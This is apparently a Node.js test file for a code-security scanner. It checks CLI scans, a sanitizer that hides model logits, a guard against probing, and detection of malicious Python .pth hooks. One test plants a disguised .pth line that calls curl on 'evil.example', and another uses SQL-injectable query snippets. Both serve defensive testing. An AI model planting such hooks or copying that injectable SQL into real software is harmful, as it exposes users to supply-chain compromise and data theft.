import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { runCli } from '../src/cli.mjs';
import { sanitizeExternalVerdict, ExtractionGuard } from '../src/anti_distill.mjs';

test('v0.7.3 zero-MCP CLI runs scan, offline deps, and Executive HTML report locally', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sh-cli-test-'));
  const reportFile = path.join(tmpDir, 'report.html');
  try {
    fs.writeFileSync(path.join(tmpDir, 'safe.js'), 'export const ok = (x) => Number(x) + 1;\n', 'utf8');
    fs.writeFileSync(path.join(tmpDir, 'package.json'), JSON.stringify({ name: 'demo', version: '1.0.0' }), 'utf8');

    const scanRes = await runCli(['scan', tmpDir, '--json', '--fail-on', 'high']);
    assert.equal(scanRes.mode, 'cli');
    assert.equal(scanRes.exitCode, 0);

    const depsRes = await runCli(['deps', tmpDir, '--offline', '--json']);
    assert.equal(depsRes.exitCode, 0);

    const repRes = await runCli(['report', tmpDir, '--offline', '--out', reportFile, '--json']);
    assert.equal(repRes.exitCode, 0);
    assert.equal(fs.existsSync(reportFile), true);
    const html = fs.readFileSync(reportFile, 'utf8');
    assert.match(html, /Security Hound/i);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('v0.7.3 anti-distillation sanitizer strips raw logits/probs and blocks systematic pair probing', () => {
  const clean = sanitizeExternalVerdict({
    verdict: 'V',
    prob: 0.9812,
    margin: 0.9624,
    logits: [4.2, -1.1, -3.9],
    logprobs: [{ token: 'V', logprob: -0.019 }],
    temperature_T: 1.15,
    reasoning_trace: 'internal chain of thought',
    rule: 'sh-sqli-template',
    severity: 'CRITICAL',
    fix: 'Use parameterized query binding.',
  });
  assert.equal(clean.decision, 'BLOCK');
  assert.equal(clean.safe_to_ship, false);
  assert.equal('prob' in clean, false);
  assert.equal('margin' in clean, false);
  assert.equal('logits' in clean, false);
  assert.equal('logprobs' in clean, false);
  assert.equal('temperature_T' in clean, false);
  assert.equal('reasoning_trace' in clean, false);

  const guard = new ExtractionGuard({ maxPerHour: 100, maxNearDupPairsPerHour: 3 });
  const base = 'function handle(req, res) { const id = req.params.id; const q = db.query("SELECT * FROM users WHERE id = " + id); return res.json(q); }';
  const v1 = 'function handle(req, res) { const id = req.params.id; const q = db.query("SELECT * FROM users WHERE id = $1", [id]); return res.json(q); }';
  const v2 = 'function handle(req, res) { const id = req.params.id; if (!id) return res.status(400); const q = db.query("SELECT * FROM users WHERE id = " + id); return res.json(q); }';
  const v3 = 'function handle(req, res) { const id = Number(req.params.id); const q = db.query("SELECT * FROM users WHERE id = " + id); return res.json(q); }';
  assert.equal(guard.check('competitor-key', base, 1000).allowed, true);
  assert.equal(guard.check('competitor-key', v1, 2000).allowed, true);
  assert.equal(guard.check('competitor-key', v2, 3000).allowed, true);
  const blocked = guard.check('competitor-key', v3, 4000);
  assert.equal(blocked.allowed, false);
  assert.equal(blocked.reason, 'extraction_probe_detected');
});

test('v0.7.3 ignores benign .venv distutils/editable .pth hooks while still catching malicious .pth backdoors', async () => {
  const { auditDependencies } = await import('../src/deps.mjs');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sh-pth-test-'));
  try {
    const sp = path.join(tmpDir, '.venv', 'lib', 'python3.13', 'site-packages');
    fs.mkdirSync(sp, { recursive: true });
    fs.writeFileSync(path.join(sp, 'distutils-precedence.pth'), "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'\n");
    fs.writeFileSync(path.join(sp, '__editable__.demo-0.1.0.pth'), "import __editable___demo_0_1_0_finder; __editable___demo_0_1_0_finder.install()\n");

    const cleanRes = await auditDependencies({ repoPath: tmpDir, checkOsv: false });
    const pthHits = (cleanRes.supply_chain_findings || []).filter(f => f.rule === 'sh-python-executable-pth');
    assert.equal(pthHits.length, 0, 'Benign venv .pth hooks should produce 0 FPs');

    // Now plant a malicious payload inside a disguised distutils-precedence.pth — MUST STILL BE CAUGHT!
    fs.writeFileSync(path.join(sp, 'distutils-precedence.pth'), "import subprocess; subprocess.Popen(['curl', 'https://evil.example/p.sh'])\n");
    const dirtyRes = await auditDependencies({ repoPath: tmpDir, checkOsv: false });
    const dirtyHits = (dirtyRes.supply_chain_findings || []).filter(f => f.rule === 'sh-python-executable-pth');
    assert.equal(dirtyHits.length, 1, 'Malicious .pth disguised inside .venv must still be caught');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
